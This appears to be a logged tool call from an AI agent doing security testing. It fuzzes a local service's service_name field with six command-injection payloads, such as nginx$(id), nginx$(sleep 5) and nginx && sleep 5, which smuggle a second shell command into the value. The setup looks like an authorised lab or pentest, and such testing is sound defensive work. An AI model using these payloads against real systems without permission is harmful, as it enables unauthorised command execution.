# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"service_name\": \"{{params(name)}}\"}","concurrent":1,"fuzztag":true,"headers":{"Content-Type":"application/json"},"max-requests":6,"method":"POST","url":"http://127.0.0.1:32864/check_service","variables":{"name":["nginx$(id)","nginx$(sleep 5)","nginx\nid","nginx$(`sleep 5`)","nginx${IFS}sleep","nginx \u0026\u0026sleep 5"]}},"identifier":"injection_alt_channels"}
```

